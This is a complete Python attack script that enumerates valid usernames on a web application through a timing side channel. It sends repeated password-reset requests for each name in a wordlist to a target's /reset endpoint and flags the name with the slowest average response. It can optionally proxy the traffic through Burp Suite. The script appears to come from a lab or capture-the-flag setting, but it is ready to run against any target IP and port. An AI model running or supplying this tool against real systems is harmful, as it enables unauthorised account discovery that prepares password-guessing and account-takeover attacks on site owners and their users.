#!/usr/bin/env python3

import argparse
import os
import platform
import requests
import time

BURP_URL = "http://127.0.0.1:8080"

KEY_DURATION = "duration"
KEY_USERNAME = "username"

class Hunter:
    def __init__(self, baseurl:str, wordlist:str, proxy:bool=False):
        if not(os.path.exists(wordlist)):
            raise FileNotFoundError(wordlist)

        self.__baseurl = baseurl.strip().strip("/")
        self.__longest = {KEY_USERNAME: str(), KEY_DURATION: 0}
        self.__proxy = proxy
        self.__wordlist = wordlist

        self.__user_times = {}
        return
    
    def __gen_usernames(self):
        """
        generator designed to yield usernames contained
        within the wordlist.
        """
        with open(self.__wordlist,"r") as fptr:
            for line in fptr.readlines():
                yield line.strip()
        return
    
    def __attempt_reset(self, username:str):
        """
        make a request to reset the password for the
        given username and add to the duration sum for
        the given user.
        """

        endpoint = "reset"
        full_url = f"{self.__baseurl}/{endpoint}"
        payload = {KEY_USERNAME: username}

        # if the proxy flag is set, set the proxies
        # that will be used to the BurpSuite URL.
        proxies = {"http": BURP_URL, "https": BURP_URL} if self.__proxy else None

        try:
            # attempt to reset the user's password and
            # collect the time it takes for the reset
            # request to complete.
            start = time.perf_counter()
            resp = requests.post(full_url, data=payload, proxies=proxies)
            resp.raise_for_status()
            duration = time.perf_counter() - start

            # add to the sum of the duration for the current username.
            self.__user_times[username] = (duration + self.__user_times.get(username, 0))

            # for debug only.
            #
            # this can be removed or kept to show the user that
            # work is being done and the program is not hanging.
            SysMsgNB(f"{username} ({duration})")
        except Exception as ex:
            ErrMsg(ex)
        
        return
    
    def find_username(self, n_iterations:int=1):
        """
        attempt to determine the username by iterating through
        the wordlist `n_iterations` times, requesting a password
        reset each time, and determining the username by taking
        the highest average duration.

        note: this can be improved by adding multithreading.
        """

        # perform N resets on each username.
        for _ in range(n_iterations):
            uname_gen = self.__gen_usernames()
            for username in uname_gen:
                self.__attempt_reset(username=username)
        
        # take the average duration over the number of iterations
        # ran in the test. this is done to help prevent one-offs
        # that could cause false positives.
        for username, duration in self.__user_times.items():
            avg_duration = duration / n_iterations
            self.__user_times[username] = avg_duration
            if avg_duration > self.__longest.get(KEY_DURATION):
                self.__longest = {KEY_USERNAME: username, KEY_DURATION: avg_duration}

        return
    
    @property
    def probable_username(self):
        return self.__longest.get(KEY_USERNAME)
    
    @property
    def longest_duration(self):
        return self.__longest.get(KEY_DURATION)

############################################################
# Global Variables
############################################################

ANSI_CLRLN = "\r\x1b[2K\r"
ANSI_RST = "\x1b[0m"
ANSI_GRN = "\x1b[32;1m"
ANSI_RED = "\x1b[31;1m"
ANSI_BLU = "\x1b[34;1m"
ANSI_YLW = "\x1b[33;1m"

HTTPS_ENABLED = False

############################################################
# Formatting Functions
############################################################

def SucMsg(msg):
    print(f"{ANSI_CLRLN}{ANSI_GRN}[+]{ANSI_RST} {msg}")
    return

def ErrMsg(msg):
    print(f"{ANSI_CLRLN}{ANSI_RED}[-]{ANSI_RST} {msg}")
    return

def InfoMsg(msg):
    print(f"{ANSI_CLRLN}{ANSI_BLU}[i]{ANSI_RST} {msg}")
    return

def InfoMsgNB(msg):
    print(f"{ANSI_CLRLN}{ANSI_BLU}[i]{ANSI_RST} {msg}", end="")
    return

def SysMsg(msg):
    print(f"{ANSI_CLRLN}{ANSI_YLW}[*]{ANSI_RST} {msg}")
    return

def SysMsgNB(msg):
    print(f"{ANSI_CLRLN}{ANSI_YLW}[*]{ANSI_RST} {msg}", end="")
    return

############################################################
# Validation Functions
############################################################

def port_type(portno):
    portno = int(portno)

    if (portno < 1) or (portno > 65535):
        raise argparse.ArgumentError("Port must be within range 1 - 65535.")

    return portno

############################################################

def main():
    scheme = str()

    if platform.system().lower() == "windows":
        os.system("")
    
    parser = argparse.ArgumentParser()

    ############################################################
    # Setup required command-line arguments.
    ############################################################
    parser.add_argument("target", help="IP address of target.", type=str)
    parser.add_argument("port", help="Port to connect to target on.", type=port_type)

    parser.add_argument("--iterations",  help="number of times to traverse wordlist", dest="iterations", default=1, type=int)
    parser.add_argument("--proxy", help="use BurpSuite to proxy requests", action="store_true", dest="proxy")
    parser.add_argument("--secure", help="use HTTPS scheme", action="store_true", dest="secure")
    parser.add_argument("--wordlist", help="username list to test", default="usernames.txt", dest="wordlist", type=str)

    args = parser.parse_args()

    target = args.target
    port = args.port
    iterations = args.iterations
    proxy = args.proxy
    secure = args.secure
    wordlist = args.wordlist

    ############################################################
    # Set HTTP scheme (HTTP or HTTPS) based on arguments.
    ############################################################
    if secure:
        scheme = "https"
    else:
        scheme = "http"

    print(f"{ANSI_RED}{'='*60}{ANSI_RST}")
    print(f"{ANSI_GRN}{'Target Information':^60}{ANSI_RST}")
    print(f"{ANSI_RED}{'='*60}{ANSI_RST}")
    InfoMsg(f"Target IP: {target}")
    InfoMsg(f"Target Port: {port}")
    InfoMsg(f"Scheme: {scheme}")
    InfoMsg(f"Iterations: {iterations}")
    InfoMsg(f"Proxy Flag: {proxy}")
    InfoMsg(f"Wordlist: {wordlist}")
    print(f"{ANSI_RED}{'='*60}{ANSI_RST}")

    baseurl = f"{scheme}://{target}:{port}"

    try:
        hunter = Hunter(baseurl=baseurl, wordlist=wordlist, proxy=proxy)
        hunter.find_username(n_iterations=iterations)
        SucMsg(f"username: {hunter.probable_username} ({hunter.longest_duration})")
    except Exception as ex:
        ErrMsg(str(ex))

    return

if __name__ == "__main__":
    main()

